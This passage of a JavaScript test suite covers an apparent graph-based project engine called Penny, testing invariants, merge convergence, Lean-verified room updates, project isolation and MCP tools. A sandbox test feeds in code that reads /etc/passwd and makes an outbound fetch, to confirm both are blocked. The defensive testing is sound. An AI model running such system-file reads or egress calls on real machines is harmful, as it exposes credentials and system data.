          body: `Body line ${step}\nSecond line ${step}`,
          parent_room_id: pid,
          reason: `Fuzz reason ${step}`
        });
      } else if (op === 1 && roomIds.length) {
        const tid = pick(roomIds);
        const res = Engine.enter_room(state, tid);
        if (state.rooms[tid] && state.rooms[tid].state === 'STALE') {
          assert.strictEqual(res.ok, false);
          assert.strictEqual(res.code, Engine.ERROR_CODES.ERR_INV3_STALE_ROOM);
        }
      } else if (op === 2 && nonStaleIds.length) {
        const tid = pick(nonStaleIds);
        Engine.add_reason_backed_rule(state, tid, {
          directive: `Fuzz rule ${step}`,
          reason: `Fuzz justification ${step}`,
          derived_from_id: pick(nonStaleIds)
        });
      } else if (op === 3) {
        Engine.appendMessage(state, { role: step % 2 ? 'user' : 'assistant', text: `Fuzz msg ${step} `.repeat(10) });
      } else if (op === 4 && nonStaleIds.length) {
        Engine.split_room(state, pick(nonStaleIds));
      } else if (op === 5 && nonStaleIds.length) {
        const rid = pick(nonStaleIds);
        if (rid !== 'room-general' && rid !== 'room-method-scientific' && rid !== 'room-method-ste-rulebook') {
          const stub = Engine.draftLeanProofStubFromRoom(state.rooms[rid]);
          Engine.verify_and_collapse(state, rid, {
            lean_code: stub,
            lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
          });
        }
      } else {
        Engine.pull_next_urgent(state);
      }

      // Assert INV_1, INV_2, INV_3, and serialization round-trip at every step
      const activeZones = Object.values(state.rooms).filter(r => r && r.state === 'ACTIVE_ZONE');
      assert.ok(activeZones.length <= 1, `INV_1 violated at step ${step}: ${activeZones.length} active zones`);
      const peek = Engine.peek_subrooms(state, 'room-general');
      if (peek.ok) {
        for (const sub of peek.subrooms) {
          assert.strictEqual(sub.body, undefined, `INV_2 violated at step ${step}`);
        }
      }
      const rt = Engine.ensureConsoleState(JSON.parse(JSON.stringify(state)));
      assert.strictEqual(rt.messages.length, state.messages.length);
      assert.strictEqual(rt.active_room_id, state.active_room_id);
    }
    return '120 seeded fuzz steps preserved INV_1..INV_3 & round-trip';
  });

  await s.runCheck('Deterministic simulation testing (DST) across 6 3-actor sync permutations', () => {
    const base = Engine.createInitialConsoleState();
    const actors = {
      phone: Engine.ensureConsoleState(JSON.parse(JSON.stringify(base))),
      pcLocal: Engine.ensureConsoleState(JSON.parse(JSON.stringify(base))),
      pcWorker: Engine.ensureConsoleState(JSON.parse(JSON.stringify(base)))
    };

    Engine.appendMessage(actors.phone, { id: 'msg-phone-dst', role: 'user', text: 'DST Phone Edit', ts: '2026-12-15T13:00:01.000Z', device_id: 'mobile' });
    Engine.create_fractal_room(actors.phone, { title: 'DST Phone Room', parent_room_id: 'room-general', reason: 'Phone branch.' });

    Engine.appendMessage(actors.pcLocal, { id: 'msg-pclocal-dst', role: 'user', text: 'DST PC Local Edit', ts: '2026-12-15T13:00:02.000Z', device_id: 'pc' });
    Engine.create_fractal_room(actors.pcLocal, { title: 'DST PC Room', parent_room_id: 'room-general', reason: 'PC branch.' });

    Engine.appendMessage(actors.pcWorker, { id: 'msg-pcworker-dst', role: 'assistant', text: 'DST Worker Edit', ts: '2026-12-15T13:00:03.000Z', device_id: 'server' });
    Engine.create_fractal_room(actors.pcWorker, { title: 'DST Worker Room', parent_room_id: 'room-general', reason: 'Worker branch.' });

    const perms = [
      ['phone', 'pcLocal', 'pcWorker'],
      ['phone', 'pcWorker', 'pcLocal'],
      ['pcLocal', 'phone', 'pcWorker'],
      ['pcLocal', 'pcWorker', 'phone'],
      ['pcWorker', 'phone', 'pcLocal'],
      ['pcWorker', 'pcLocal', 'phone']
    ];

    for (const order of perms) {
      let acc = Engine.mergeConsoleStateLWW(actors[order[0]], actors[order[1]]);
      acc = Engine.mergeConsoleStateLWW(acc, actors[order[2]]);
      const texts = acc.messages.map(m => m.text);
      const titles = Object.values(acc.rooms).map(r => r.title);
      assert.ok(texts.includes('DST Phone Edit') && texts.includes('DST PC Local Edit') && texts.includes('DST Worker Edit'));
      assert.ok(titles.includes('DST Phone Room') && titles.includes('DST PC Room') && titles.includes('DST Worker Room'));
    }
    return 'all 6 3-actor merge permutations converged with 0 loss';
  });

  return s.finish();
}

async function runYamlVisionAndAtomicMutationSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const serverMod = require(path.join(PROJECT_DIR, 'server.js'));

  await s.runCheck('assembleZonePromptPayload always shows YAML Spec and hides raw Lean code until inspect_room_lean', () => {
    const state = Engine.createInitialConsoleState();
    const r = Engine.create_fractal_room(state, {
      title: 'Vault YAML Guard',
      subject: 'Checks YAML always visible and Lean hidden.',
      parent_room_id: 'room-general',
      reason: 'Verify passive AI vision isolation.',
      logic_contract: { if_inputs: ['vault_armed'], do_action: 'arm', then_outputs: ['armed'] }
    }).room;
    Engine.enter_room(state, r.id);

    const leanSecretMarker = 'theorem vault_yaml_guard_secret_99 (vault_armed : Prop) (h : vault_armed) : vault_armed := by exact h';
    const col = Engine.verify_and_collapse(state, r.id, {
      lean_code: leanSecretMarker,
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
    });
    assert.strictEqual(col.ok, true);

    // Re-enter verified room to inspect active Zone prompt
    Engine.enter_room(state, r.id);
    const payload = Engine.assembleZonePromptPayload(state, { userMessage: 'Review this topic.' });
    assert.ok(payload.prompt.includes('YAML Spec:'), 'Active Zone prompt must include YAML Spec');
    assert.ok(payload.prompt.includes('vault_armed'), 'YAML Spec must show contract inputs');
    assert.strictEqual(payload.prompt.includes('vault_yaml_guard_secret_99'), false, 'Raw lean_code must NOT leak into passive AI vision');

    const insp = Engine.inspect_room_lean(state, r.id);
    assert.strictEqual(insp.ok, true);
    assert.strictEqual(insp.lean_code, leanSecretMarker);

    state.rooms[r.id].state = 'STALE';
    const staleInsp = Engine.inspect_room_lean(state, r.id);
    assert.strictEqual(staleInsp.ok, false);
    assert.strictEqual(staleInsp.code, Engine.ERROR_CODES.ERR_INV3_STALE_ROOM);
    return 'YAML always visible, raw Lean hidden until inspect_room_lean';
  });

  await s.runCheck('mutate_room_spec_and_lean atomically rolls back on sorry, 1=1, or YAML/Lean mismatch', async () => {
    const state = Engine.createInitialConsoleState();
    const r = Engine.create_fractal_room(state, {
      title: 'Atomic Lock Room',
      subject: 'Initial lock spec.',
      parent_room_id: 'room-general',
      reason: 'Verify atomic rollback on failed verify.',
      logic_contract: { if_inputs: ['brass_key'], do_action: 'unlock', then_outputs: ['open'] }
    }).room;

    const goodLean = 'theorem atomic_lock_ok (brass_key : Prop) (h : brass_key) : brass_key := by exact h';
    const realPass = { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 };

    const initMut = Engine.mutate_room_spec_and_lean(state, r.id, {
      yaml_patch: { subject: 'Brass key verified lock.' },
      lean_code: goodLean,
      lean_verification: realPass,
      auto_collapse: true
    });
    assert.strictEqual(initMut.ok, true);
    assert.strictEqual(state.rooms[r.id].state, 'VERIFIED_COLLAPSED');

    // Attempt 1: sorry -> must fail and leave subject & lean untouched
    const sorryMut = Engine.mutate_room_spec_and_lean(state, r.id, {
      yaml_patch: { subject: 'CORRUPTED_SUBJECT_1' },
      lean_code: 'theorem atomic_sorry (brass_key : Prop) : brass_key := by sorry',
      lean_verification: realPass
    });
    assert.strictEqual(sorryMut.ok, false);
    assert.strictEqual(sorryMut.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);
    assert.strictEqual(state.rooms[r.id].subject, 'Brass key verified lock.');
    assert.strictEqual(state.rooms[r.id].lean_verification.lean_code, goodLean);

    // Attempt 2: vacuous 1 = 1 -> must fail and roll back
    const vacMut = Engine.mutate_room_spec_and_lean(state, r.id, {
      yaml_patch: { subject: 'CORRUPTED_SUBJECT_2' },
      lean_code: 'theorem vac_ok : 1 = 1 := rfl',
      lean_verification: realPass
    });
    assert.strictEqual(vacMut.ok, false);
    assert.strictEqual(vacMut.code, Engine.ERROR_CODES.ERR_SPEC_WEAKENED);
    assert.strictEqual(state.rooms[r.id].subject, 'Brass key verified lock.');

    // Attempt 3: YAML changed to different input without updating Lean -> must fail ERR_SPEC_WEAKENED and roll back
    const mismatchMut = Engine.mutate_room_spec_and_lean(state, r.id, {
      yaml_patch: {
        subject: 'Changed to retinal scan only.',
        logic_contract: { if_inputs: ['retinal_scan'], do_action: 'unlock', then_outputs: ['open'] }
      },
      lean_verification: realPass
    });
    assert.strictEqual(mismatchMut.ok, false);
    assert.strictEqual(mismatchMut.code, Engine.ERROR_CODES.ERR_SPEC_WEAKENED);
    assert.strictEqual(state.rooms[r.id].logic_contract.if_inputs[0], 'brass_key');

    // Attempt 4: Update BOTH YAML and Lean together -> must pass and commit
    const bothLean = 'theorem atomic_retinal_ok (retinal_scan : Prop) (h : retinal_scan) : retinal_scan := by exact h';
    const realLeanCheck = await serverMod.runRealLean4Verify(bothLean);
    const localLean = findLocalLeanBinary();
    const bothMut = Engine.mutate_room_spec_and_lean(state, r.id, {
      yaml_patch: {
        subject: 'Retinal scan verified lock.',
        logic_contract: { if_inputs: ['retinal_scan'], do_action: 'unlock', then_outputs: ['open'] }
      },
      lean_code: bothLean,
      lean_verification: localLean.found ? realLeanCheck : realPass
    });
    assert.strictEqual(bothMut.ok, true);
    assert.strictEqual(state.rooms[r.id].logic_contract.if_inputs[0], 'retinal_scan');
    assert.strictEqual(state.rooms[r.id].lean_verification.lean_code, bothLean);
    return 'atomic rollback + coordinated YAML+Lean verify verified';
  });

  return s.finish();
}

async function runProjectIsolationAndNativeGraphSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('Project KB isolation scopes pull, audit, tree, and Zone prompt cleanly', () => {
    const state = Engine.createInitialConsoleState();
    const pA = Engine.create_project(state, { id: 'proj-alpha', title: 'Alpha Project', reason: 'Alpha workspace.' });
    assert.strictEqual(pA.ok, true);
    const alphaSub = Engine.create_fractal_room(state, {
      title: 'Alpha Rule Room',
      parent_room_id: pA.project.root_room_id,
      reason: 'Alpha rule.'
    });
    assert.strictEqual(alphaSub.ok, true);

    const pB = Engine.create_project(state, { id: 'proj-beta', title: 'Beta Project', reason: 'Beta workspace.' });
    assert.strictEqual(pB.ok, true);
    const betaContested = Engine.create_fractal_room(state, {
      title: 'Beta Clash Room',
      parent_room_id: pB.project.root_room_id,
      reason: 'Beta clash.'
    });
    assert.strictEqual(betaContested.ok, true);
    Engine.update_room_notes(state, betaContested.room.id, { state: 'CONTESTED' });
    // Inject an orphaned room in proj-beta with empty reason
    state.rooms['room-beta-orphan'] = Engine.ensureConsoleState({
      rooms: {
        'room-beta-orphan': {
          id: 'room-beta-orphan',
          project_id: 'proj-beta',
          title: 'Beta Orphan',
          parent_room_id: pB.project.root_room_id,
          state: 'BELIEVED'
        }
      }
    }).rooms['room-beta-orphan'];

    const sw = Engine.switch_project(state, 'proj-alpha');
    assert.strictEqual(sw.ok, true);
    assert.strictEqual(state.active_project_id, 'proj-alpha');
    assert.strictEqual(state.active_room_id, pA.project.root_room_id);

    const pullA = Engine.computeCompletionPull(state);
    assert.ok(!pullA.ranked.some(r => r.room_id === betaContested.room.id || r.room_id === 'room-beta-orphan'), 'proj-beta leaked into proj-alpha completion pull');

    const auditA = Engine.audit_reason_provenance(state);
    assert.strictEqual(auditA.ok, true, `Expected clean proj-alpha audit, got: ${JSON.stringify(auditA)}`);

    const treeA = Engine.formatTreeView(state);
    assert.ok(treeA.includes('Alpha Rule Room') && !treeA.includes('Beta Clash Room'), 'Tree leaked cross-project room');

    const zoneA = Engine.assembleZonePromptPayload(state, { userMessage: 'Check Alpha status' });
    assert.ok(!zoneA.prompt.includes('Beta Clash Room'), 'Zone prompt leaked cross-project CONTESTED room');

    const projList = Engine.list_projects(state);
    assert.strictEqual(projList.projects.length, 2);
    return 'strict project isolation verified across pull, audit, tree, and Zone';
  });

  await s.runCheck('Native graph primitives (add_web_edge, update_room_notes, mark_room_stale) and LWW preserve projects', () => {
    const devA = Engine.createInitialConsoleState();
    const p1 = Engine.create_project(devA, { id: 'proj-one', title: 'Project One', reason: 'First project.' });
    assert.strictEqual(p1.ok, true);
    const rOld = Engine.create_fractal_room(devA, { title: 'Old Spec', parent_room_id: p1.project.root_room_id, reason: 'Old spec.' });
    const rNew = Engine.create_fractal_room(devA, { title: 'New Spec', parent_room_id: p1.project.root_room_id, reason: 'New spec.' });

    const edgeRes = Engine.add_web_edge(devA, {
      source_id: rNew.room.id,
      target_id: p1.project.root_room_id,
      type: 'SUPPORTS',
      reason: 'Supports root goal.'
    });
    assert.strictEqual(edgeRes.ok, true);
    assert.strictEqual(edgeRes.edge.status, 'approved');

    const updRes = Engine.update_room_notes(devA, rNew.room.id, { append_body: 'Updated invariant notes.' });
    assert.strictEqual(updRes.ok, true);
    assert.ok(updRes.room.body.includes('Updated invariant notes.'));

    const staleRes = Engine.mark_room_stale(devA, rOld.room.id, {
      superseded_by_id: rNew.room.id,
      reason: 'Replaced by New Spec.'
    });
    assert.strictEqual(staleRes.ok, true);
    assert.strictEqual(devA.rooms[rOld.room.id].state, 'STALE');
    assert.strictEqual(Engine.enter_room(devA, rOld.room.id).code, Engine.ERROR_CODES.ERR_INV3_STALE_ROOM);

    const devB = Engine.ensureConsoleState(JSON.parse(JSON.stringify(devA)));
    const p2 = Engine.create_project(devB, { id: 'proj-two', title: 'Project Two', reason: 'Second project.' });
    assert.strictEqual(p2.ok, true);
    devB.updated_at = new Date(Date.now() + 5000).toISOString();

    const merged = Engine.mergeConsoleStateLWW(devA, devB);
    assert.strictEqual(merged.active_project_id, 'proj-two');
    assert.ok(merged.projects['proj-one'] && merged.projects['proj-two']);
    return 'native graph primitives + LWW project sync verified';
  });

  await s.runCheck('Sec 16: Boundary Contract Handshake (INV_2 L1-only, limitation pushback, auto-resolve)', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-sec16', title: 'Sec 16 Handshake', reason: 'Verify L1 contract negotiation.' });
    const rootId = p.project.root_room_id;

    const nodeA = Engine.create_fractal_room(state, {
      title: 'Dispatch Consumer',
      parent_room_id: rootId,
      reason: 'Needs driver_name and mc_number.',
      logic_contract: { if_inputs: ['driver_name', 'mc_number'], do_action: 'dispatch_load', then_outputs: ['dispatch_packet'] }
    }).room;
    const nodeB = Engine.create_fractal_room(state, {
      title: 'Carrier Booklet',
      parent_room_id: rootId,
      reason: 'Outputs MC number only.',
      body: 'PRIVATE_BODY_MARKER_DO_NOT_LOAD',
      logic_contract: {
        if_inputs: ['carrier_id'],
        do_action: 'lookup_mc',
        then_outputs: ['mc_number'],
        limitations: ['Does not store driver names']
      }
    }).room;
    const nodeC = Engine.create_fractal_room(state, {
      title: 'Driver Roster',
      parent_room_id: rootId,
      reason: 'Provides driver_name.',
      logic_contract: { if_inputs: ['carrier_id'], do_action: 'lookup_driver', then_outputs: ['driver_name'] }
    }).room;

    const edgeAB = Engine.add_web_edge(state, {
      source_id: nodeA.id,
      target_id: nodeB.id,
      type: 'BRIDGES_TO',
      reason: 'Consumer expects MC and driver name.'
    });
    assert.strictEqual(edgeAB.ok, true);
    const hs1 = edgeAB.contract_handshake;
    assert.ok(hs1 && hs1.ok === true, 'Expected contract_handshake result');
    assert.strictEqual(hs1.body_loaded, false, 'INV_2: body_loaded must be false');
    assert.ok(!hs1.inspected_fields.includes('body'), 'INV_2: body must not be in inspected_fields');
    assert.strictEqual(hs1.fulfilled.length, 1);
    assert.strictEqual(hs1.fulfilled[0].input, 'mc_number');
    assert.strictEqual(hs1.unmet.length, 1);
    assert.strictEqual(hs1.unmet[0].input, 'driver_name');
    assert.ok(hs1.unmet[0].reason.includes('Does not store driver names'), `Expected limitation reason, got: ${hs1.unmet[0].reason}`);
    assert.strictEqual(hs1.fully_satisfied, false);
    assert.deepStrictEqual(state.rooms[nodeA.id].logic_contract.unbound_ifs, ['driver_name']);
    assert.ok(state.rooms[nodeA.id].yaml_spec.includes('unbound_ifs: [driver_name]'));
    assert.ok(state.rooms[nodeB.id].yaml_spec.includes('limitations:'));

    const urgBefore = Engine.computeRoomUrgency(state, state.rooms[nodeA.id]);
    assert.strictEqual(urgBefore.blocker_kind, 'UNBOUND_CONTRACT_INPUT');
    assert.ok(urgBefore.score >= 8, `Expected urgency >= 8 for unbound IF, got ${urgBefore.score}`);

    Engine.enter_room(state, nodeA.id);
    const urgAfter = Engine.computeRoomUrgency(state, state.rooms[nodeA.id]);
    assert.strictEqual(urgAfter.score, urgBefore.score, 'UNBOUND_CONTRACT_INPUT urgency must remain invariant on enter_room');

    const edgeAC = Engine.add_web_edge(state, {
      source_id: nodeA.id,
      target_id: nodeC.id,
      type: 'BRIDGES_TO',
      reason: 'Add driver roster to satisfy missing driver_name.'
    });
    assert.strictEqual(edgeAC.ok, true);
    assert.strictEqual(edgeAC.contract_handshake.body_loaded, false);
    // driver_name fulfilled by C; mc_number already satisfied by approved edge A->B
    assert.strictEqual(edgeAC.contract_handshake.source_unbound_ifs.length, 0, 'All unbound_ifs should clear once B and C cover them');
    assert.strictEqual(state.rooms[nodeA.id].logic_contract.unbound_ifs, undefined);
    return 'Sec 16 L1 handshake, limitation pushback, urgency escalation, and auto-clear verified';
  });

  await s.runCheck('penny-mcp server.js exposes 49 tools and sets isError=true on tool failure', () => {
    const mcpPath = path.join(PROJECT_DIR, 'penny-mcp', 'server.js');
    const liveConsolePath = path.join(PROJECT_DIR, 'exocortex_console.json');
    let tmpDir = null;
    const mcpEnv = Object.assign({}, process.env);
    if (!fs.existsSync(liveConsolePath)) {
      tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-mcp-46-'));
      const seedPath = path.join(tmpDir, 'exocortex_console.json');
      fs.writeFileSync(seedPath, JSON.stringify(Engine.createInitialConsoleState(), null, 2), 'utf8');
      mcpEnv.PENNY_STATE_FILE = seedPath;
    }
    try {
      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }),
        JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_enter_room', arguments: { room_id: 'room-does-not-exist-xyz' } } })
      ].join('\n') + '\n';
      const r = spawnSync(process.execPath, [mcpPath], {
        input: reqs,
        encoding: 'utf8',
        timeout: 8000,
        windowsHide: true,
        env: mcpEnv
      });
    assert.strictEqual(r.status, 0, `MCP exited ${r.status}: ${r.stderr}`);
    const lines = String(r.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
    const listResp = lines.find(m => m.id === 2);
    assert.ok(listResp && listResp.result && Array.isArray(listResp.result.tools));
    const names = new Set(listResp.result.tools.map(t => t.name));
    assert.strictEqual(names.size, 50, `Expected 50 MCP tools, got ${names.size}`);
    [
      'penny_get_diagnostics',
      'penny_update_node_columns',
      'penny_record_abduction',
      'penny_clear_context',
      'penny_list_projects',
      'penny_create_project',
      'penny_switch_project',
      'penny_add_edge',
      'penny_update_room',
      'penny_mark_stale',
      'penny_get_urgency',
      'penny_check_completeness',
      'penny_resolve_contradiction',
      'penny_design_code',
      'penny_set_room_output',
      'penny_set_output_blueprint',
      'penny_generate_program',
      'penny_audit_code_architecture',
      'penny_build_project',
      'penny_compile_ste',
      'penny_certify_project',
      'penny_get_ste_rulebook',
      'penny_check_entailment',
      'penny_check_python_contract'
    ].forEach(n => assert.ok(names.has(n), `Missing new MCP tool ${n}`));

    const failResp = lines.find(m => m.id === 3);
    assert.ok(failResp && failResp.result);
    assert.strictEqual(failResp.result.isError, true, 'Expected isError=true when tool returns ok=false');
    return `${names.size} MCP tools listed + isError=true verified`;
    } finally {
      if (tmpDir) { try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {} }
    }
  });

  return s.finish();
}

async function runP1P2P3HardeningBridgeAndSec13Suite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('P1: POST /api/run-test enforces zero-egress sandbox and allows safe JS', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-p1-'));
    const baseUrl = `http://127.0.0.1:${testPort}`;
    const child = spawn(process.execPath, ['server.js'], {
      cwd: PROJECT_DIR,
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_AUTH_DISABLED: '1',
        PENNY_DATA_DIR: tmpDir,
        PENNY_DISABLE_CLOUD_WORKER: '1'
      }),
      stdio: ['ignore', 'pipe', 'pipe'],
      windowsHide: true
    });
    try {
      await waitForServerReady(baseUrl, 5000);
      const fsBlocked = await httpRequestJson(`${baseUrl}/api/run-test`, 'POST', {
        code: "const fs = require('fs'); fs.readFileSync('/etc/passwd', 'utf8');"
      });
      assert.strictEqual(fsBlocked.status, 200);
      assert.strictEqual(fsBlocked.json.ok, false);
      assert.strictEqual(fsBlocked.json.error_kind, 'EGRESS_BLOCKED');

      const fetchBlocked = await httpRequestJson(`${baseUrl}/api/run-test`, 'POST', {
        code: "fetch('https://example.com');"
      });
      assert.strictEqual(fetchBlocked.status, 200);
      assert.strictEqual(fetchBlocked.json.ok, false);
      assert.strictEqual(fetchBlocked.json.error_kind, 'EGRESS_BLOCKED');

      const safeOk = await httpRequestJson(`${baseUrl}/api/run-test`, 'POST', {
        code: 'console.log(2 + 2);'
      });
      assert.strictEqual(safeOk.status, 200);
      assert.strictEqual(safeOk.json.ok, true);
      assert.strictEqual(String(safeOk.json.stdout || '').trim(), '4');
      return '/api/run-test zero-egress sandbox verified';
    } finally {
      try { child.kill('SIGTERM'); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('P1: Zero hardcoded Gemini fallback keys, PID temp writes, and per-user RTDB rules', () => {
    const filesToScan = ['server.js', 'penny_cli.js', 'console.js', 'app.js'];
    for (const fname of filesToScan) {
      const txt = fs.readFileSync(path.join(PROJECT_DIR, fname), 'utf8');
      assert.ok(!txt.includes('AQ.Ab8RN6'), `Hardcoded fallback key found in ${fname}`);
    }
    const srvTxt = fs.readFileSync(path.join(PROJECT_DIR, 'server.js'), 'utf8');
    const cliTxt = fs.readFileSync(path.join(PROJECT_DIR, 'penny_cli.js'), 'utf8');
    const ioTxt = fs.readFileSync(path.join(PROJECT_DIR, 'penny_io.js'), 'utf8');
    assert.ok(!/\.tmp['"]\s*;/.test(srvTxt), 'Static .tmp filename found in server.js');
    assert.ok(!/\.tmp['"]\s*;/.test(cliTxt), 'Static .tmp filename found in penny_cli.js');
    assert.ok(ioTxt.includes('${process.pid}'), 'Expected PID-scoped temp filenames in unified penny_io.js');
    assert.ok(srvTxt.includes('pennyIo.writeJsonAtomic') && cliTxt.includes('pennyIo.writeConsoleStateFile'), 'Expected server.js & penny_cli.js to delegate atomic writes to penny_io.js');

    const rulesPath = fs.existsSync(path.join(PROJECT_DIR, 'database.rules.json'))
      ? path.join(PROJECT_DIR, 'database.rules.json')
      : path.join(PROJECT_DIR, 'database.rules.example.json');
    const rules = JSON.parse(fs.readFileSync(rulesPath, 'utf8'));
    assert.ok(rules.rules && rules.rules.exocortex_v36 && rules.rules.users && rules.rules.users.$uid);
    assert.ok(String(rules.rules.users.$uid['.read'] || '').includes('auth.uid === $uid'));
    assert.ok(String(rules.rules.users.$uid['.write'] || '').includes('auth.uid === $uid'));
    return 'keys scrubbed, PID temp writes & per-user RTDB rules verified';
  });

  await s.runCheck('P2: Visual App loads Engine, enforces real Lean 4 honesty, and uses Console Bridge', () => {
    const idxHtml = fs.readFileSync(path.join(PROJECT_DIR, 'index.html'), 'utf8');
    const engineIdx = idxHtml.indexOf('exocortex_engine.js');
    const appIdx = idxHtml.indexOf('app.js');
    assert.ok(engineIdx !== -1 && appIdx !== -1 && engineIdx < appIdx, 'index.html must load exocortex_engine.js before app.js');

    const appTxt = fs.readFileSync(path.join(PROJECT_DIR, 'app.js'), 'utf8');
    assert.ok(appTxt.includes('function getRtdbNamespace()') && appTxt.includes('projectConsoleStateToVisualNodes'));
    assert.ok(appTxt.includes('/api/console/state') && appTxt.includes('/api/console/chat') && appTxt.includes('/api/lean/verify'));

    const vm = require('vm');
    const appNorm = appTxt.replace(/\r\n/g, '\n');
    const fnMatch = appNorm.match(/function runStrictLeanCheck\([\s\S]*?\n\}\n/);
    assert.ok(fnMatch, 'runStrictLeanCheck must exist in app.js');
    const ctx = { window: { ExocortexEngine: Engine }, checkAiLogicContradiction: () => ({ contradicts: false }) };
    vm.runInNewContext(fnMatch[0], ctx);
    const clientOnly = ctx.runStrictLeanCheck('theorem t (p : Prop) (h : p) : p := by exact h', null, {});
    assert.strictEqual(clientOnly.ok, false, 'Client-only regex check must not claim ok=true');
    assert.strictEqual(clientOnly.status, 'PRECHECK_ONLY');
    assert.strictEqual(clientOnly.precheck_ok, true);
    return 'Visual App Console bridge & honest Lean 4 precheck verified';
  });

  await s.runCheck('P3: Foundation-First priority, blast-radius elevation, and clash deduplication', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-sec13', title: 'Dispatch Platform', reason: 'Test priority ranking' });
    assert.strictEqual(p.ok, true);
    const rFound = Engine.create_fractal_room(state, {
      title: 'Local VM & SQLite Storage Architecture',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Core runtime hosting.',
      arch_tier: 'foundation',
      enter: false
    }).room;
    Engine.add_reason_backed_rule(state, rFound.id, { directive: 'Cap RAM at 1.5 GB', reason: '6 GB host limit', derived_from_id: p.active_room_id });

    const rTweakSec = Engine.create_fractal_room(state, {
      title: 'Rotate Hardcoded Auth Token Rules',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Security boundary tweak.',
      arch_tier: 'detail',
      enter: false
    }).room;
    Engine.update_room_notes(state, rTweakSec.id, { body: 'Security boundary update for credential rotation.' });

    const rClashA = Engine.create_fractal_room(state, {
      title: 'Driver Form Button Color',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Local UX choice.',
      arch_tier: 'detail',
      enter: false
    }).room;
    const rClashB = Engine.create_fractal_room(state, {
      title: 'Driver Chat Emoji Style',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Local UX choice 2.',
      arch_tier: 'detail',
      enter: false
    }).room;
    Engine.add_web_edge(state, {
      source_id: rClashA.id,
      target_id: rClashB.id,
      type: 'CONTRADICTS',
      reason: 'Two minor UX styles clash.',
      stage_proposal: false
    });

    const pull = Engine.computeCompletionPull(state, { project_id: 'proj-sec13' });
    const byId = new Map(pull.ranked.map(x => [x.room_id, x]));
    assert.strictEqual(pull.deduped_clash_count, 1, 'Expected single CONTRADICTS pair deduplicated');
    assert.ok(byId.get(rTweakSec.id).elevated_by_blast_radius, 'Expected security tweak elevated');
    assert.ok(byId.get(rFound.id).score > byId.get(rClashA.id).score, 'Foundation blocker must outrank local UX clash');
    assert.ok(byId.get(rTweakSec.id).score > byId.get(rClashA.id).score, 'Security-impact tweak must outrank local UX clash');
    assert.strictEqual(byId.get(rClashB.id).deduped_clash, true, 'Secondary clash partner must be deduped');
    return 'Foundation-first, blast-radius elevation & clash dedup verified';
  });

  await s.runCheck('P3: Operational completeness detector + ingestDocuments reason fix + CLI commands', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-gap', title: 'Broker Bot', reason: 'Test gap detection' });
    const rProc = Engine.create_fractal_room(state, {
      title: 'Email Reply Pipeline',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Handles broker replies.',
      logic_contract: { if_inputs: ['qualified_lead_id'], do_action: 'send reply', then_outputs: ['quote_sent'] },
      enter: false
    }).room;
    Engine.update_room_notes(state, rProc.id, { body: 'Processes broker replies via SQLite database and console UI.' });

    const comp = Engine.analyzeOperationalCompleteness(state, { project_id: 'proj-gap' });
    assert.ok(comp.missing_stages.some(m => m.stage_id === 'INPUT_SOURCING'), 'Expected INPUT_SOURCING missing');
    assert.ok(comp.missing_stages.some(m => m.stage_id === 'RUNTIME_DEPLOY_SECURITY'), 'Expected RUNTIME_DEPLOY_SECURITY missing');
    assert.ok(comp.missing_details.some(d => d.kind === 'UNBOUND_UPSTREAM_INPUT'));

    // Verify live Auto Pitcher tracker if local exocortex_console.json exists (skipped on fresh clones)
    const liveConsolePath = path.join(PROJECT_DIR, 'exocortex_console.json');
    if (fs.existsSync(liveConsolePath)) {
      const realConsole = JSON.parse(fs.readFileSync(liveConsolePath, 'utf8'));
      if (realConsole.projects && realConsole.projects['proj-autopitcher']) {
        const apComp = Engine.analyzeOperationalCompleteness(realConsole, { project_id: 'proj-autopitcher' });
        assert.strictEqual(apComp.ok, true);
        assert.strictEqual(apComp.covered_stage_count, 6, `Expected Auto Pitcher to cover 6/6 stages, got ${apComp.covered_stage_count}`);
        assert.ok(!apComp.missing_stages.some(m => m.stage_id === 'INPUT_SOURCING'), 'Expected Auto Pitcher INPUT_SOURCING to be mapped');
      }
    }

    // Verify ingestDocuments populates non-empty reason & keeps 0 orphans
    const ing = Engine.ingestDocuments(state, [{ name: 'notes.md', content: '# Sourcing\nWe scrape DAT load boards.' }], { project_id: 'proj-gap' });
    assert.strictEqual(ing.ok, true);
    const audit = Engine.audit_reason_provenance(state, { project_id: 'proj-gap' });
    assert.strictEqual(audit.ok, true, `Expected 0 provenance issues after ingest, got ${JSON.stringify(audit)}`);

    const cliHelp = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny_cli.js'), '--help'], { encoding: 'utf8', windowsHide: true });
    assert.strictEqual(cliHelp.status, 0);
